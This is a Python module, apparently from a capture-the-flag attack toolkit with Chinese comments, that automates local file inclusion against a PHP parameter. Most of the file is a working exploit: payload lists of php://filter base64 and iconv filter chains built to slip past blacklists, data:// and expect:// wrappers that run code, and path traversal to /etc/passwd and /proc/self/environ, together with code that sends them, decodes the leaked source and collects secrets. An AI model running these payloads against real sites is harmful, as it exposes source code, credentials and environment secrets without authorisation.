"""文件包含 / 任意文件读取：wrapper 探测 -> base64 读源码 -> iconv 绕过 -> 常见敏感文件。"""
from __future__ import annotations

import base64
import re

from .util import Budget, Run, hit, say, step, trim, warn
from .web import Session, strip_param

NULLS = ["%00", "", "%2500"]

WRAPPERS = [
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "php://filter/convert.iconv.UTF-8.UTF-16/resource=index.php",
    "php://filter/convert.iconv.UTF-8.UTF-16le|convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode|convert.iconv.UTF-8.UTF-16/resource=index.php",
    "php://filter/read=convert.iconv.UTF-8.UTF-16le/resource=index.php",
    "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",
    "data://text/plain,<?php phpinfo();?>",
    "phar://upload.phar/x",
    "zip://upload.zip#x",
    "expect://id",
    "/etc/passwd",
    "../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "php://filter/resource=/etc/passwd",
]

# 读源码时的 iconv 链片段：用来把被黑名单拦掉的 base64 换成等价的 iconv 序列
ICONV_CHAINS = [
    "convert.iconv.UTF-8.UTF-16",
    "convert.iconv.UTF-8.UTF-16le",
    "convert.iconv.UTF-8.UTF-16be",
    "convert.iconv.UTF-8.UTF-7",
    "convert.iconv.UTF-8.UTF-32",
    "convert.iconv.UTF-8.UTF-7|convert.base64-encode",
    "convert.base64-encode|convert.iconv.UTF-8.UTF-16",
    "convert.iconv.UTF-8.UTF-16|convert.iconv.UTF-16.UTF-8|convert.base64-encode",
    "convert.iconv.UTF-8.UTF-16le|convert.iconv.UTF-16le.UTF-8",
]


def decode_any(blob: str) -> str:
    """从响应里尽量解出源码：base64 / 直接文本 / 十六进制。"""
    cands = re.findall(r"[A-Za-z0-9+/=]{40,}", blob or "")
    for c in cands:
        pad = c + "=" * (-len(c) % 4)
        try:
            raw = base64.b64decode(pad, validate=False)
        except Exception:
            continue
        try:
            txt = raw.decode("utf-8")
        except UnicodeDecodeError:
            try:
                txt = raw.decode("latin-1")
            except Exception:
                continue
        if re.search(r"<\?php|function|echo|include|session|flag", txt, re.I):
            return txt
    return blob or ""


class LFI:
    def __init__(self, url: str, param: str = "file", budget: float = 200,
                 out: Run | None = None, sess: Session | None = None):
        self.url = url
        self.param = param
        self.bud = Budget(budget)
        self.run = out or Run("lfi")
        self.s = sess or Session(timeout=8)

    def req(self, value: str) -> str:
        r = self.s.get(strip_param(self.url, self.param),
                        params={**(getattr(self, "extra", None) or {}), self.param: value})
        self.run.harvest(r.text)
        return r.text

    def baseline(self) -> int:
        b = strip_len = len(self.req("__ctf_not_exist__.php"))
        self.run.save("baseline.txt", f"len={strip_len}")
        say(f"  基线（不存在文件）-> {strip_len}B")
        return strip_len

    def probe(self, blen: int) -> str:
        step("wrapper / 路径 过滤情况")
        good = []
        for w in WRAPPERS:
            if self.bud.over(2):
                break
            body = self.req(w)
            n = len(body)
            low = body.lower()
            if n < 80 and re.search(r"hacker|no |error|denied|forbidden|not allow", low):
                say(f"  BLOCK  {w} -> {trim(body, 50)}")
            elif n == blen:
                say(f"  同基线 {w} -> {n}B（软 404 / 未回显，不算通过）")
            else:
                say(f"  PASS   {w} -> {n}B")
                good.append(w)
        self.run.save("pass_wrappers.txt", "\n".join(good))
        return good[0] if good else ""

    def read_source(self, blen: int) -> str:
        step("读源码")
        for w in WRAPPERS[:8] + [f"php://filter/{c}/resource=index.php" for c in ICONV_CHAINS]:
            if self.bud.over(2):
                break
            body = self.req(w)
            if len(body) == blen or not body:
                continue
            txt = decode_any(body)
            if re.search(r"<\?php|function|include|flag\{|CTF\{", txt, re.I):
                name = re.sub(r"[^A-Za-z0-9]+", "_", w)[-60:]
                self.run.save(f"src_{name}.txt", txt)
                hit(f"源码命中: {w}")
                self.run.harvest(txt)
                return txt
        warn("没读到源码（可能不是包含点 / 过滤很严）")
        return ""

    def sensitive(self, blen: int) -> None:
        step("常见敏感文件")
        for p in ("/etc/passwd", "/flag", "/flag.txt", "../flag", "../flag.txt",
                  "/proc/self/environ", "/proc/self/cmdline", "/var/www/html/flag.php"):
            if self.bud.over(1):
                break
            body = self.req(p)
            if len(body) == blen or not body:
                continue
            if re.search(r"root:.*:0:0:|flag\{|CTF\{|CTF2\{", body, re.I):
                hit(f"命中 {p}")
                self.run.save("sensitive.txt", body)
                self.run.harvest(body)
                return

    def run_all(self) -> list[str]:
        step(f"文件包含 {self.url}  参数 {self.param}")
        blen = self.baseline()
        if blen < 10:
            warn("目标无响应：检查 URL / 参数名")
            self.run.report()
            return []
        self.probe(blen)
        if not self.run.flags:
            self.read_source(blen)
        if not self.run.flags:
            self.sensitive(blen)
        self.run.report()
        return list(self.run.flags)
